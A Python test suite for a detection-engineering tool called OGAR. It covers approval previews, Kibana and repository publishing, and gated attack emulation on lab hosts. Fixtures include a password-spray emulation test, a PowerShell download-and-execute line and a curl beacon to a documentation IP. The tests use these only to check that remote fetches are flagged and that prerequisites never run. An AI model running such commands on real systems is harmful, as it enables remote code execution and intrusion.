"""What the approver sees, publish options, candidate detail, stage, emulation over the API,
OGAR's own emulation as finding context, and the CLI's optional ``-o``."""

from __future__ import annotations

import uuid
from collections.abc import AsyncIterator
from datetime import timedelta
from pathlib import Path
from typing import Any

import httpx
import pytest
import typer
from sqlalchemy import select
from typer.testing import CliRunner

from ogar.actuator import detections as actions
from ogar.actuator.service import Actuator
from ogar.agents import roles
from ogar.agents.deps import Deps
from ogar.agents.engine import run_mission
from ogar.agents.reporter import build_report
from ogar.api.app import app
from ogar.cli import main as cli
from ogar.config import EmulationHost
from ogar.db.models import ActionRequestRow, AuditLogRow, OperationRow
from ogar.domain.models import Operation
from ogar.emulation import service as emulation
from ogar.emulation.atomics import AtomicTest, load_tests
from ogar.emulation.context import _same_technique, mission_window
from ogar.knowledge.models import AssetInput, AssetKind
from ogar.services import operations
from tests.conftest import ANALYST, T0, make_scope
from tests.helpers import C2, scripted_team
from tests.unit.test_emulation_review import _candidate

ATOMIC = """\
attack_technique: T1110.003
display_name: Password Spraying
atomic_tests:
- name: Password Spray all Domain Users
  auto_generated_guid: 90bc2e54-6c84-47a5-9439-0a2a92b4b175
  supported_platforms: [linux]
  input_arguments:
    user_file:
      description: File with the user names
      type: path
      default: /tmp/users.txt
    password:
      description: Password to spray
      type: string
      default: Spring2026
  dependency_executor_name: sh
  dependencies:
  - description: |
      The user list #{user_file} must exist
    prereq_command: |
      test -f #{user_file}
    get_prereq_command: |
      curl -o #{user_file} https://example.invalid/users.txt
  executor:
    name: sh
    elevation_required: false
    command: |
      for u in $(cat #{user_file}); do echo "$u #{password}"; done
    cleanup_command: |
      rm -f #{user_file}
- name: Spray one user
  auto_generated_guid: 11111111-2222-3333-4444-555555555555
  supported_platforms: [linux]
  executor:
    name: sh
    command: echo one
"""


@pytest.fixture
async def client(deps: Deps) -> AsyncIterator[httpx.AsyncClient]:
    app.state.deps = deps
    app.state.tasks = set()
    async with httpx.AsyncClient(
        transport=httpx.ASGITransport(app=app), base_url="http://ogar.test"
    ) as http:
        yield http


async def _allow(deps: Deps, operation: Operation, kinds: list[str]) -> Operation:
    scope = make_scope(allowed_actions=kinds)
    async with deps.sessions() as session, session.begin():
        row = await session.get(OperationRow, operation.id)
        assert row is not None
        row.scope = scope.model_dump(mode="json")
    return operation.model_copy(update={"scope": scope})


def _setup(deps: Deps, tmp_path: Path) -> None:
    settings = deps.settings
    settings.evidence.root = deps.query.store.root  # type: ignore[attr-defined]
    settings.detection.repo_path = tmp_path / "repo"
    settings.detection.kibana_spaces_allowlist = ["dev"]
    settings.siem.elastic.kibana_url = "https://kibana.test"
    folder = tmp_path / "atomics" / "T1110.003"
    folder.mkdir(parents=True)
    (folder / "T1110.003.yaml").write_text(ATOMIC)
    settings.emulation.atomics_path = tmp_path / "atomics"
    settings.emulation.hosts = [
        EmulationHost(name="lab-victim", target="ogar-lab-victim-1", entities=["10.0.0.77"]),
    ]
    deps.actuator = Actuator(deps.sessions, settings)
    deps.actuator.register(actions.REPO_COMMIT, actions.repo_commit)
    deps.actuator.register(actions.KIBANA_RULE, actions.kibana_rule_create)
    deps.actuator.register(emulation.EMULATION_RUN, emulation.execute)


ALL = [actions.REPO_COMMIT, actions.KIBANA_RULE, emulation.EMULATION_RUN]


async def test_the_approver_sees_the_rule_the_files_and_the_command(
    client: httpx.AsyncClient, deps: Deps, operation: Operation, tmp_path: Path
) -> None:
    mission_id, cand = await _candidate(deps, operation)
    _setup(deps, tmp_path)
    allowed = await _allow(deps, operation, ALL)
    from ogar.detection.publish import request_publication

    await request_publication(deps, allowed, mission_id, cand, actor=ANALYST, kibana_space="dev")
    queued = await client.post(
        f"/api/operations/{operation.id}/detections/{cand}/emulation",
        json={"test": "T1071.001", "host": "lab-victim", "arguments": {"count": "2"}},
    )
    assert queued.status_code == 201
    body = queued.json()
    assert body["id"] == body["action_id"] and body["kind"] == "emulation.run"

    listed = (await client.get(f"/api/operations/{operation.id}/actions")).json()
    by_kind = {a["kind"]: a for a in listed}

    kibana = by_kind["kibana.rule_create"]["preview"]
    assert kibana["kind"] == "kibana.rule_create" and kibana["space"] == "dev"
    assert kibana["rule_name"] == "Connection to known C2 address"
    assert kibana["language"] == "esql" and C2 in kibana["query"]
    assert kibana["enabled"] is False and kibana["severity"] == "high"
    assert kibana["risk_score"] == 73 and kibana["techniques"] == ["T1059"]
    assert kibana["interval"] == "5m" and kibana["from"] == "now-9m"
    assert kibana["threshold"] is None and kibana["index"] == []
    rule_text = await client.get(f"/api/artifacts/{kibana['artifact_sha256']}")
    assert rule_text.status_code == 200 and '"enabled": false' in rule_text.text

    repo = by_kind["repo.commit"]["preview"]
    assert repo["branch"].startswith("ogar/")
    paths = {f["path"] for f in repo["files"]}
    assert any(p.startswith("rules/") and p.endswith(".toml") for p in paths)
    assert "[rule]" in repo["rule_toml"] and repo["rule_toml_truncated"] is False
    for f in repo["files"]:  # everything the preview names can be fetched
        fetched = await client.get(f"/api/artifacts/{f['sha256']}")
        assert fetched.status_code == 200 and len(fetched.content) == f["size"]

    emu = by_kind["emulation.run"]["preview"]
    assert emu["host"] == "lab-victim" and emu["technique_id"] == "T1071.001"
    assert emu["executor"] == "sh" and "seq 1 2" in emu["command"]
    assert emu["cleanup"] is None and emu["cleanup_skipped"] is False
    assert "no cleanup" in emu["cleanup_note"] and emu["prerequisites"] == []

    # the preview is read from the stored params, not from what the summary claims
    async with deps.sessions() as session, session.begin():
        row = (
            await session.execute(
                select(ActionRequestRow).where(ActionRequestRow.kind == "emulation.run")
            )
        ).scalar_one()
        row.summary = "harmless ping"
    again = (await client.get(f"/api/operations/{operation.id}/actions")).json()
    shown = next(a for a in again if a["kind"] == "emulation.run")
    assert shown["summary"] == "harmless ping" and "seq 1 2" in shown["preview"]["command"]


async def test_candidate_detail_and_stage(
    client: httpx.AsyncClient, deps: Deps, operation: Operation, tmp_path: Path
) -> None:
    mission_id, cand = await _candidate(deps, operation)
    _setup(deps, tmp_path)
    detail = (await client.get(f"/api/operations/{operation.id}/detections/{cand}")).json()
    assert detail["ref"] == cand and detail["mission_id"] == str(mission_id)
    assert detail["kind"] == "elastic" and detail["stage"] == "build"
    assert detail["rule_path"].endswith(".toml") and "[rule]" in detail["rule_toml"]
    assert detail["kibana_rule"]["enabled"] is False
    assert detail["backtest"]["total_hits"] == 30
    assert detail["validation"]["ok"] is True and detail["validation"]["checks"]
    assert detail["triage_guide"] and {f["path"] for f in detail["files"]} >= {"kibana_rule.json"}
    assert (
        await client.get(f"/api/operations/{operation.id}/detections/zzzzzzzz")
    ).status_code == 404

    moved = await client.put(
        f"/api/operations/{operation.id}/detections/{cand}/stage",
        json={"stage": "tuning"},
        headers={"X-Ogar-User": "anna"},
    )
    assert moved.status_code == 200 and moved.json()["stage"] == "tuning"
    assert "tuning" in moved.json()["stage_history"]
    bad = await client.put(
        f"/api/operations/{operation.id}/detections/{cand}/stage", json={"stage": "nonsense"}
    )
    assert bad.status_code == 422
    async with deps.sessions() as session:
        audit = (
            (
                await session.execute(
                    select(AuditLogRow).where(AuditLogRow.action == "detection.stage_set")
                )
            )
            .scalars()
            .all()
        )
    assert [(a.actor_id, a.outcome) for a in audit] == [("anna", "tuning")]


async def test_publish_options_explain_what_publishing_needs(
    client: httpx.AsyncClient, deps: Deps, operation: Operation, tmp_path: Path
) -> None:
    mission_id, cand = await _candidate(deps, operation)
    _setup(deps, tmp_path)
    await _allow(deps, operation, [actions.KIBANA_RULE])
    url = f"/api/operations/{operation.id}/detections/publish-options"
    options = (await client.get(url)).json()
    assert options == {
        "repo_commit_allowed": False,
        "repo_action": "repo.commit",
        "kibana_rule_create_allowed": True,
        "kibana_spaces": ["dev"],
        "kibana_writer_configured": False,  # no write key
        "missing_actions": ["repo.commit"],
    }
    refused = await client.post(
        f"/api/operations/{operation.id}/detections/{cand}/publish",
        json={"mission_id": str(mission_id), "kibana_space": "dev"},
    )
    assert refused.status_code == 409
    assert refused.json()["code"] == "action_not_allowed"
    assert "not allowed in operation" in refused.json()["detail"]

    deps.settings.detection.kibana_write_api_key = "k"  # type: ignore[assignment]
    await _allow(deps, operation, [actions.REPO_COMMIT])
    options = (await client.get(url)).json()
    assert options["repo_commit_allowed"] is True and options["missing_actions"] == []
    assert options["kibana_rule_create_allowed"] is False
    assert options["kibana_writer_configured"] is True


async def test_emulation_over_the_api(
    client: httpx.AsyncClient, deps: Deps, operation: Operation, tmp_path: Path
) -> None:
    _mission_id, cand = await _candidate(deps, operation)
    _setup(deps, tmp_path)
    base = f"/api/operations/{operation.id}"
    options = (await client.get(f"{base}/emulation/options")).json()
    assert options == {
        "hosts": [{"name": "lab-victim", "platform": "linux"}],
        "allowed": False,
        "elevation_allowed": False,
    }

    assert (await client.get(f"{base}/emulation/tests")).status_code == 422
    found = (await client.get(f"{base}/emulation/tests", params={"technique": "T1110"})).json()
    spray = next(t for t in found if t["name"].startswith("Password Spray"))
    assert spray["guid"].startswith("90bc2e54") and spray["has_prerequisites"] is True
    assert spray["fetches_remote"] is True
    assert spray["arguments"][0] == {
        "name": "user_file",
        "default": "/tmp/users.txt",
        "description": "File with the user names",
    }
    one = next(t for t in found if t["name"] == "Spray one user")
    assert one["has_prerequisites"] is False and one["fetches_remote"] is False
    assert one["arguments"] == []
    by_text = (
        await client.get(f"{base}/emulation/tests", params={"q": "spray", "limit": 1})
    ).json()
    assert len(by_text) == 1

    request = {"test": "90bc2e54", "host": "lab-victim"}
    url = f"{base}/detections/{cand}/emulation"
    blocked = await client.post(url, json=request)
    assert blocked.status_code == 409 and blocked.json()["code"] == "action_not_allowed"

    await _allow(deps, operation, ALL)
    assert (await client.get(f"{base}/emulation/options")).json()["allowed"] is True
    unknown = await client.post(url, json=request | {"host": "prod-db-01"})
    assert unknown.status_code == 422 and unknown.json()["code"] == "host_not_allowed"
    queued = await client.post(url, json=request)
    assert queued.status_code == 201
    assert queued.json()["summary"].endswith(
        "- HAS PREREQUISITES NOT RUN BY OGAR - DOWNLOADS FROM THE INTERNET"
    )
    row = next(
        a
        for a in (await client.get(f"{base}/actions")).json()
        if a["id"] == queued.json()["action_id"]
    )
    assert row["status"] == "pending"  # nothing ran
    assert row["preview"]["has_prerequisites"] is True
    assert row["preview"]["fetches_remote"] is True
    assert row["preview"]["cleanup"] == "rm -f /tmp/users.txt"

    # verification of an action that has not run says so, and is audited as the caller's act
    verified = await client.post(
        f"{base}/actions/{row['id']}/verify", headers={"X-Ogar-User": "anna"}
    )
    assert verified.status_code == 200
    assert verified.json()["verdict"] == "not_run" and verified.json()["candidate_id"]
    missing = await client.post(f"{base}/actions/{uuid.uuid4()}/verify")
    assert missing.status_code == 404 and missing.json()["code"] == "action_not_found"
    async with deps.sessions() as session:
        audited = (
            await session.execute(
                select(AuditLogRow).where(AuditLogRow.action == "emulation.verified")
            )
        ).scalar_one()
    assert audited.actor_id == "anna" and audited.outcome == "not_run"


def test_prerequisites_are_parsed_listed_and_never_run(tmp_path: Path) -> None:
    folder = tmp_path / "T1110.003"
    folder.mkdir()
    (folder / "T1110.003.yaml").write_text(ATOMIC)
    tests = {t.name: t for t in load_tests(tmp_path)}
    spray = tests["Password Spray all Domain Users"]
    assert spray.has_prerequisites and spray.dependency_executor == "sh"
    assert spray.dependencies[0].get_prereq_command.startswith("curl ")  # parsed ...
    rendered = spray.render_prerequisites({"user_file": "/srv/u.txt"})
    assert rendered == [
        {
            "description": "The user list /srv/u.txt must exist",
            "check": "test -f /srv/u.txt",
            "executor": "sh",
        }
    ]
    assert "curl" not in str(rendered) and "invalid" not in str(rendered)  # ... but never listed
    assert spray.fetches_remote is True  # the install step curls a file
    assert not tests["Spray one user"].has_prerequisites
    assert not tests["Spray one user"].fetches_remote
    # the built-in lab set has no prerequisites and no payload download (the beacon
    # discards the body)
    builtin = load_tests(None)
    assert not any(t.has_prerequisites for t in builtin)
    assert not any(t.fetches_remote for t in builtin)


def test_an_executor_that_downloads_a_script_is_marked() -> None:
    downloaded = AtomicTest(
        technique_id="T1059.001",
        name="Download and execute",
        guid="aaaaaaaa-bbbb-cccc-dddd-eeeeeeeeeeee",
        platforms=["windows"],
        executor="powershell",
        command="IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.7/a.ps1')",
    )
    beacon = AtomicTest(
        technique_id="T1071.001",
        name="Beacon",
        guid="bbbbbbbb-bbbb-cccc-dddd-eeeeeeeeeeee",
        platforms=["linux"],
        executor="sh",
        command='curl -s -m 3 -o /dev/null "http://203.0.113.7/checkin" || true',
    )
    assert downloaded.fetches_remote is True
    assert beacon.fetches_remote is False


def test_cli_lists_prerequisite_tests_and_can_hide_them(tmp_path: Path) -> None:
    folder = tmp_path / "atomics" / "T1110.003"
    folder.mkdir(parents=True)
    (folder / "T1110.003.yaml").write_text(ATOMIC)
    config = tmp_path / "config.yaml"
    config.write_text(f"emulation:\n  atomics_path: {tmp_path / 'atomics'}\n")
    runner = CliRunner()
    full = runner.invoke(
        cli.app, ["emulation", "tests", "--technique", "T1110.003", "--config", str(config)]
    )
    assert full.exit_code == 0, full.output
    spray = next(line for line in full.output.splitlines() if "Password Spray" in line)
    assert "prereq" in spray and "fetch" in spray
    self_contained = runner.invoke(
        cli.app,
        ["emulation", "tests", "--technique", "T1110.003", "--no-prereqs", "--config", str(config)],
    )
    assert (
        "Password Spray" not in self_contained.output and "Spray one user" in self_contained.output
    )


async def test_cli_operation_option_is_checked_when_given(deps: Deps, operation: Operation) -> None:
    deps.llm = scripted_team()
    mission = await deps.hunt.create_mission(
        operation, title="C2", input_text="C2 beaconing", actor=ANALYST
    )
    assert await cli._check_operation(deps, None, mission.id) is None
    op = await cli._check_operation(deps, "op-test", mission.id)
    assert op is not None and op.id == operation.id
    with pytest.raises(operations.OperationNotFoundError):
        await cli._check_operation(deps, "no-such-op")
    other = uuid.uuid4()
    async with deps.sessions() as session, session.begin():
        session.add(
            OperationRow(
                id=other,
                name="op-other",
                phase=operation.phase.value,
                classification="JAWNE",
                scope=make_scope().model_dump(mode="json"),
            )
        )
    with pytest.raises(typer.Exit):  # the mission does not belong to that operation
        await cli._check_operation(deps, "op-other", mission.id)


def test_emulation_context_follows_the_technique() -> None:
    assert _same_technique(["T1059"], "T1059.001")
    assert _same_technique(["T1059.001"], "T1059")
    assert not _same_technique(["T1059"], "T1071.001")
    assert _same_technique([], "T1071.001")
    assert _same_technique(["T1059"], None)


async def test_findings_overlapping_ogars_own_emulation_carry_context(
    client: httpx.AsyncClient, deps: Deps, operation: Operation, tmp_path: Path
) -> None:
    deps.llm = scripted_team()
    deps.settings.engine.planner_debounce_s = 0.0
    _setup(deps, tmp_path)
    deps.settings.emulation.hosts += [
        EmulationHost(name="quiet-host", target="q", entities=["10.9.9.9"])
    ]
    mission = await deps.hunt.create_mission(
        operation, title="C2", input_text="C2 beaconing", actor=ANALYST
    )
    await roles.run_intake(deps, operation, mission.id)
    await run_mission(deps, operation, mission.id)
    (finding,) = (await deps.hunt.snapshot(mission.id)).of("finding")
    assert finding.props["entities"] == ["10.0.0.77", C2]

    sibling = uuid.uuid4()  # another operation of the SAME environment
    foreign = uuid.uuid4()  # an operation of another environment
    async with deps.sessions() as session, session.begin():
        for op_id, name, env in (
            (sibling, "op-sibling", "default"),
            (foreign, "op-foreign", "other"),
        ):
            session.add(
                OperationRow(
                    id=op_id, name=name, phase=operation.phase.value, classification="JAWNE",
                    scope=make_scope().model_dump(mode="json"), environment=env,
                )
            )  # fmt: skip

        def run(
            op_id: uuid.UUID, host: str, at: Any, *, technique: str = "T1059", **params: Any
        ) -> ActionRequestRow:
            return ActionRequestRow(
                id=uuid.uuid4(), operation_id=op_id, kind="emulation.run", summary="s",
                params={"host": host, "technique_id": technique, "test_name": "Shell", **params},
                status="executed", requested_by="human:x", classification="JAWNE",
                result={
                    "host": host,
                    "started_at": at.isoformat(),
                    "finished_at": (at + timedelta(minutes=2)).isoformat(),
                },
            )  # fmt: skip

        session.add_all(
            [
                run(operation.id, "lab-victim", T0 + timedelta(hours=1)),  # by configured address
                run(
                    sibling, "web-lab", T0 + timedelta(hours=2), skipped_cleanup="rm x"
                ),  # by asset
                run(
                    operation.id, "lab-victim", T0 + timedelta(hours=1), technique="T1071.001"
                ),  # same host, another technique
                run(operation.id, "quiet-host", T0 + timedelta(hours=1)),  # other host
                run(operation.id, "lab-victim", T0 + timedelta(days=30)),  # outside the window
                run(foreign, "lab-victim", T0 + timedelta(hours=1)),  # other environment
            ]
        )
    await deps.knowledge.upsert_assets(
        "default",
        [AssetInput(kind=AssetKind.HOST, key="web-lab", names=["web-lab"], ips=[C2])],
        actor=ANALYST,
    )

    state = (await client.get(f"/api/missions/{mission.id}")).json()
    node = next(n for n in state["nodes"] if n["kind"] == "finding")
    context = node["emulation_context"]
    assert [(c["host"], c["operation"], c["kept_artifacts"]) for c in context] == [
        ("lab-victim", "op-test", False),
        ("web-lab", "op-sibling", True),
    ]
    assert set(context[0]) == {
        "action_id", "operation", "host", "technique_id", "test_name",
        "started_at", "finished_at", "kept_artifacts",
    }  # fmt: skip
    assert context[0]["technique_id"] == "T1059" and context[0]["test_name"] == "Shell"
    assert "T1071.001" not in {c["technique_id"] for c in context}

    listed = (await client.get(f"/api/operations/{operation.id}/findings")).json()
    assert [c["host"] for c in listed[0]["emulation_context"]] == ["lab-victim", "web-lab"]

    # a mission window narrower than the operation's drops runs outside it
    async with deps.sessions() as session, session.begin():
        row = await deps.hunt.get_mission(mission.id)
        session.add(row)
        merged = await session.merge(row)
        merged.window_from = T0 + timedelta(hours=1, minutes=30)
        merged.window_to = T0 + timedelta(hours=3)
    narrowed = (await client.get(f"/api/missions/{mission.id}")).json()
    node = next(n for n in narrowed["nodes"] if n["kind"] == "finding")
    assert [c["host"] for c in node["emulation_context"]] == ["web-lab"]
    assert mission_window(operation, await deps.hunt.get_mission(mission.id)).start == (
        T0 + timedelta(hours=1, minutes=30)
    )

    report = await build_report(deps, operation, mission.id)
    assert "OGAR emulation context: T1059 'Shell' on `web-lab`" in report
    assert "context only, not a verdict" in report
